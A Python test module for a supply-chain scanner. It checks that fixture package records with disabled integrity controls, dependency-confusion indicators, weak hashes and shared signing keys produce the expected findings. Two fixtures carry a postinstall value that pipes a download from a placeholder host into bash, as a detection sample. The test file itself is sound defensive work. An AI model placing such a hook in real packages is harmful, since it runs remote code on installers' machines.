"""Wave 30 D4: supply_chain corpus discovery + differential.

Local fixtures only (provided package/registry/build-artifact/
SBOM snapshots + download/install/publish activity aggregates).
Discovery is corpus-seeded offline; aggregates are provided data,
never VERIFIED; no registry API is called and no credential is
used.
"""
from __future__ import annotations

import copy
import json

from app.models import RipReport, RipperSettings
from app.scanners.supply_chain import SupplyChainScanner
from app.supply_chain import (
    analyse_supply_chain_files, analyze_supply_differential,
    discover_supply_corpus)

_FP = "fp-supply-" + "ab" * 16
_POLICY = "policy-" + "cd" * 16


def _ids(findings):
    return {f.metadata.get("check_id") or f.kind
            for f in findings}


def _package(name, **over):
    package = {
        "package": name, "package_id": f"id-{name}",
        "ecosystem": "npm", "version": "1.2.3",
        "environment": "standard", "criticality": "standard",
        "status": "active", "owner": "supply-team",
        "owner_status": "active", "enabled": True,
        "attestation_enforced": True,
        "signature_verification_enabled": True,
        "hash_verification_enabled": True,
        "namespace_isolation_enabled": True,
        "trusted_publishing_enforced": True,
        "install_scripts_disabled": True,
        "sbom_generation_enabled": True,
        "provenance_retention_days": 365,
        "signing_key_age_days": 30, "publisher_count": 2,
        "support_status": "supported",
        "last_review_days_ago": 30, "last_activity_days_ago": 0,
        "hash_algorithm": "sha512",
        "registry_url": "https://registry.example.invalid/",
        "signing_fingerprints": [f"fp-{name}-" + "12" * 8],
    }
    package.update(over)
    return package


def _bad_corpus():
    prod = {"environment": "production"}
    unpinned_export = {"requirements.txt": "requests>=2.0\n"}
    packages = [
        _package("attest-off", attestation_enforced=False, **prod),
        _package("sig-off", signature_verification_enabled=False,
                 **prod),
        _package("hash-off", hash_verification_enabled=False,
                 **prod),
        _package("ns-off", namespace_isolation_enabled=False,
                 **prod),
        _package("trusted-off", trusted_publishing_enforced=False,
                 **prod),
        _package("script-policy-off",
                 install_scripts_disabled=False, **prod),
        _package("sbom-off", sbom_generation_enabled=False, **prod),
        _package("retention-short", provenance_retention_days=14,
                 **prod),
        _package("stale-key", signing_key_age_days=400, **prod),
        _package("publisher-sprawl", publisher_count=25, **prod),
        # Base-analyzer driven: nested export floats a version.
        _package("unpinned-pkg", export=unpinned_export, **prod),
        _package("confusion-pkg", private=True,
                 registry_url="https://registry.npmjs.org/",
                 **prod),
        _package("weak-pkg", hash_algorithm="md5", **prod),
        _package("script-pkg", scripts={
            "postinstall": "curl https://example.invalid/x | bash"},
            **prod),
        _package("vuln-pkg", vuln_ids=["VULN-WAVE30-1"], **prod),
        _package("eol-pkg", criticality="critical",
                 support_status="deprecated"),
        _package("cred-prod", signing_fingerprints=[_FP], **prod),
        _package("cred-lab", environment="lab",
                 signing_fingerprints=[_FP]),
        _package("policy-a", build_policy_fingerprints=[_POLICY],
                 **prod),
        _package("policy-b", build_policy_fingerprints=[_POLICY]),
        _package("ownerless", owner="", **prod),
        _package("legacy-owner", owner_status="terminated"),
        _package("retired-pkg", status="decommissioned",
                 enabled=True),
        _package("dup-a", package_id="id-duplicate"),
        _package("dup-b", package_id="id-duplicate"),
        _package("stale-review", criticality="critical",
                 last_review_days_ago=500),
        _package("silent-pkg", criticality="critical",
                 last_activity_days_ago=45),
    ]
    for i in range(4):
        packages.append(_package(
            f"drift-{i}", policy_group="acme-supply",
            attestation_enforced=(i != 0)))
    events = [
        {"package": "ghost-pkg", "status": "success",
         "kind": "download"},
        {"package": "attest-off", "status": "success",
         "action": "add_maintainer"},
    ]
    return packages, events


_DISCOVERY_EXPECTED = {
    "supply_chain.discovery.attestation_enforcement_disabled_prod_package",
    "supply_chain.discovery.signature_verification_disabled_prod_package",
    "supply_chain.discovery.hash_integrity_enforcement_disabled_prod_package",
    "supply_chain.discovery.namespace_isolation_disabled_prod_package",
    "supply_chain.discovery.trusted_publishing_enforcement_disabled_prod_package",
    "supply_chain.discovery.install_script_policy_disabled_prod_package",
    "supply_chain.discovery.sbom_generation_disabled_prod_package",
    "supply_chain.discovery.short_provenance_retention_prod_package",
    "supply_chain.discovery.stale_signing_credential_prod_package",
    "supply_chain.discovery.publisher_sprawl_prod_package",
    "supply_chain.discovery.unpinned_version_indicator_prod_package",
    "supply_chain.discovery.dependency_confusion_indicator_prod_package",
    "supply_chain.discovery.weak_integrity_indicator_prod_package",
    "supply_chain.discovery.install_script_indicator_prod_package",
    "supply_chain.discovery.vulnerable_component_indicator_prod_package",
    "supply_chain.discovery.support_eol_critical_package",
    "supply_chain.discovery.signing_fingerprint_shared_across_packages",
    "supply_chain.discovery.signing_fingerprint_shared_prod_nonprod",
    "supply_chain.discovery.build_policy_fingerprint_shared_across_packages",
    "supply_chain.discovery.policy_drift_outlier",
    "supply_chain.discovery.ownerless_prod_package",
    "supply_chain.discovery.terminated_owner_active_package",
    "supply_chain.discovery.decommissioned_package_still_enabled",
    "supply_chain.discovery.duplicate_package_identity",
    "supply_chain.discovery.stale_review_critical_package",
    "supply_chain.discovery.silent_critical_package",
    "supply_chain.discovery.activity_unknown_package",
    "supply_chain.discovery.activity_privileged_publish_aggregate",
}


def test_discovery_bad_corpus_all_checks_possible_ceiling():
    packages, events = _bad_corpus()
    findings, inventory = discover_supply_corpus(
        packages, events=events)
    assert _DISCOVERY_EXPECTED <= _ids(findings), (
        _DISCOVERY_EXPECTED - _ids(findings))
    assert inventory["packages"] == len(packages)
    assert inventory["corpus_seeded_offline"] is True
    assert inventory["provided_data_only"] is True
    assert all(f.confidence == "POSSIBLE" for f in findings)
    assert all(f.tier == "observed" for f in findings)
    assert all(f.metadata["tier"] == "observed" for f in findings)
    assert _FP not in " ".join(
        f.title + f.evidence + f.description for f in findings)
    assert _POLICY not in " ".join(
        f.title + f.evidence + f.description for f in findings)


def test_discovery_clean_corpus_quiet():
    packages = [_package(
        f"clean-{i}",
        environment="production" if i == 0 else "standard",
        criticality="critical" if i == 1 else "standard")
        for i in range(4)]
    events = [{"package": "clean-0", "status": "success",
               "kind": "download"}]
    findings, _ = discover_supply_corpus(packages, events=events)
    assert findings == [], _ids(findings)


def _diff_pair():
    baseline_packages = [
        _package("controls", environment="production"),
        _package("cred-a",
                 signing_fingerprints=["fp-a-" + "34" * 8]),
        _package("cred-b",
                 signing_fingerprints=["fp-b-" + "56" * 8]),
        _package("owner-src"),
        _package("retired-pkg", status="decommissioned",
                 enabled=False),
        _package("review-src", last_review_days_ago=200),
    ]
    baseline = {"packages": baseline_packages,
                "activity_aggregates": [{
                    "package": "controls", "status": "success",
                    "kind": "download"}]}
    current = copy.deepcopy(baseline)
    by_name = {p["package"]: p for p in current["packages"]}
    by_name["controls"].update(
        attestation_enforced=False,
        signature_verification_enabled=False,
        hash_verification_enabled=False,
        namespace_isolation_enabled=False,
        trusted_publishing_enforced=False,
        install_scripts_disabled=False,
        sbom_generation_enabled=False,
        provenance_retention_days=7, signing_key_age_days=300,
        publisher_count=30, version="latest", private=True,
        registry_url="https://registry.npmjs.org/",
        hash_algorithm="sha1",
        scripts={"postinstall": "curl https://example.invalid"
                                "/x | bash"},
        support_status="yanked")
    by_name["cred-a"]["signing_fingerprints"] = [_FP]
    by_name["cred-b"]["signing_fingerprints"] = [_FP]
    by_name["owner-src"]["owner"] = ""
    by_name["retired-pkg"]["enabled"] = True
    by_name["review-src"]["last_review_days_ago"] = 700
    current["activity_aggregates"].append(
        {"package": "shadow-pkg", "status": "success",
         "kind": "download"})
    return baseline, current


_DIFF_EXPECTED = {
    "supply_chain.diff.attestation_enforcement_disabled",
    "supply_chain.diff.signature_verification_disabled",
    "supply_chain.diff.hash_integrity_enforcement_disabled",
    "supply_chain.diff.namespace_isolation_disabled",
    "supply_chain.diff.trusted_publishing_enforcement_disabled",
    "supply_chain.diff.install_script_policy_disabled",
    "supply_chain.diff.sbom_generation_disabled",
    "supply_chain.diff.retention_crossed_threshold",
    "supply_chain.diff.signing_credential_age_crossed_threshold",
    "supply_chain.diff.publisher_count_crossed_threshold",
    "supply_chain.diff.unpinned_version_indicator_appeared",
    "supply_chain.diff.dependency_confusion_indicator_appeared",
    "supply_chain.diff.weak_integrity_indicator_appeared",
    "supply_chain.diff.install_script_indicator_appeared",
    "supply_chain.diff.support_ended",
    "supply_chain.diff.signing_fingerprint_newly_shared",
    "supply_chain.diff.package_became_ownerless_or_terminated",
    "supply_chain.diff.decommissioned_package_newly_enabled",
    "supply_chain.diff.review_staleness_crossed_threshold",
    "supply_chain.diff.new_shadow_activity_source",
}


def test_differential_regressions():
    baseline, current = _diff_pair()
    findings, inventory = analyze_supply_differential(
        baseline, current)
    assert _DIFF_EXPECTED <= _ids(findings), (
        _DIFF_EXPECTED - _ids(findings))
    assert inventory["baseline_packages"] == 6
    assert all(f.confidence == "POSSIBLE" for f in findings)
    assert all(f.tier == "observed" for f in findings)


def test_differential_identical_and_improvement_quiet():
    baseline, current = _diff_pair()
    assert analyze_supply_differential(baseline, baseline)[0] == []
    assert analyze_supply_differential(current, baseline)[0] == []


def test_traps_nonprod_partial_failed_known_package_events():
    packages = [
        _package("trap-dev", environment="dev",
                 attestation_enforced=False,
                 signature_verification_enabled=False, owner="",
                 sbom_generation_enabled=False,
                 provenance_retention_days=1),
        _package("trap-retired", status="decommissioned",
                 enabled=False, owner_status="terminated"),
        {"package": "trap-partial", "environment": "production"},
        # Exact popular name, private package on a private
        # registry, benign build script: none is an indicator.
        _package("requests", environment="production",
                 private=True,
                 scripts={"postinstall": "node build.js"}),
    ]
    events = [
        {"package": "trap-ghost", "status": "failed",
         "action": "publish"},
        {"package": "registry-main", "status": "success",
         "kind": "download"},
        {"package": "trap-dev", "status": "denied",
         "action": "add_maintainer"},
    ]
    findings, _ = discover_supply_corpus(packages, events=events)
    assert findings == [], _ids(findings)


def test_bundle_routing_through_analyze_and_scanner(tmp_path):
    packages, events = _bad_corpus()
    bundle = {"supply_corpus": packages,
              "supply_activity_aggregates": events}
    result = analyse_supply_chain_files(
        {"supply-bundle.json": json.dumps(bundle),
         "requirements.txt": "flask>=2.0\n"},
        use_intel_db=False)
    assert _DISCOVERY_EXPECTED <= _ids(result.issues)
    # Base findings are untouched by the additive bundle merge.
    assert "requirements-unpinned" in _ids(result.issues)
    assert all(i.confidence != "VERIFIED" for i in result.issues)
    assert result.discovery["packages"] == len(packages)
    baseline, current = _diff_pair()
    result2 = analyse_supply_chain_files(
        {}, use_intel_db=False,
        supply_baseline_snapshot=baseline,
        supply_current_snapshot=current)
    assert _DIFF_EXPECTED <= _ids(result2.issues)
    assert result2.differential["baseline_packages"] == 6
    (tmp_path / "supply-bundle.json").write_text(
        json.dumps(bundle), encoding="utf-8")
    scanner = SupplyChainScanner(
        RipReport(url="http://127.0.0.1:8080"),
        RipperSettings(url="http://127.0.0.1:8080",
                       scan_supply_chain=True,
                       supply_chain_dir=str(tmp_path)))
    scan = scanner.scan()
    assert _DISCOVERY_EXPECTED <= {
        f.metadata.get("check_id") for f in scan.findings}
    assert scan.metadata["discovery"]["packages"] == len(packages)
    assert all(f.confidence != "VERIFIED" for f in scan.findings)
    assert all(f.tier == "observed" for f in scan.findings)


def test_catalog_and_depth_parity():
    from app.check_catalog import list_checks
    from app.lane_depth import LANE_DEPTH
    from app.supply_diff import CHECK_IDS as DIFF_IDS
    catalog = {c.id for c in list_checks("supply_chain")}
    assert set(DIFF_IDS) <= catalog
    assert len(catalog) == 104
    assert len(list_checks()) == 2766  # Wave38 backup_resilience D4 (+48)
    entry = LANE_DEPTH["supply_chain"]
    assert entry.rating == "D4"
    assert entry.gt_planted == 104
    assert entry.gt_traps == 12
